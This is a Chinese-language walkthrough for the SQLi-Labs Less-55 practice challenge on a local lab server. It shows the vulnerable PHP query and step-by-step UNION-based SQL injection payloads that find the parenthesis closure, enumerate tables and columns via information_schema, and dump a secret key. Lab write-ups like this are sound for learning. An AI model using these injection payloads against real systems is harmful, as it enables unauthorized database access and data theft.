# SQLi-Labs Less-55 Challenge-2 通关笔记

> Challenge-1（L54）是 `'`，Challenge-2 是 `($id)`——**数字 + 括号**。

---

## 一、基本信息

| 项目 | 内容 |
| --- | --- |
| 关卡 | Less-55 (Challenge-2) |
| 地址 | `http://localhost/sqli-labs/Less-55/` |
| 闭合 | **`)`** |
| 目标 | dump `challenges` 库随机表里的 secret key |
| 限制 | 10 次 |

---

## 二、后台代码

```php
$sql = "SELECT * FROM security.users WHERE id=($id) LIMIT 0,1";
```

**数字型 + 一层括号。**

**闭合符 = `)`**

---

## 三、payload

### 3.1 确认闭合

```
?id=-1) union select 1,2,3 -- 
```

**实测：`Your Login name:2`、`Your Password:3`**

### 3.2 四步流程

```
# 1. 库名
?id=-1) union select 1,database(),3 -- 

# 2. 表名
?id=-1) union select 1,group_concat(table_name),3
from information_schema.tables where table_schema=database() -- 

# 3. 列名
?id=-1) union select 1,group_concat(column_name),3
from information_schema.columns where table_name='<表名>' and table_schema=database() -- 

# 4. secret
?id=-1) union select 1,<secret_XXXX>,3 from <表名> -- 
```

### 3.3 提交

**把 secret 填进页面底部表单，点 Submit。**

**成功 → `Less-55-1.jpg`；失败 → `slap1.jpg`。**

---

## 四、踩坑

- **`-` 不会被过滤**，`-1` 可用
- 括号必须补 `)`
- 10 次限制，别乱试

---

## 五、总结

| 要点 | 内容 |
| --- | --- |
| 闭合 | `)` |
| 流程 | 同 L54（库→表→列→数据） |
| 结果 | 提交 secret 通关 |
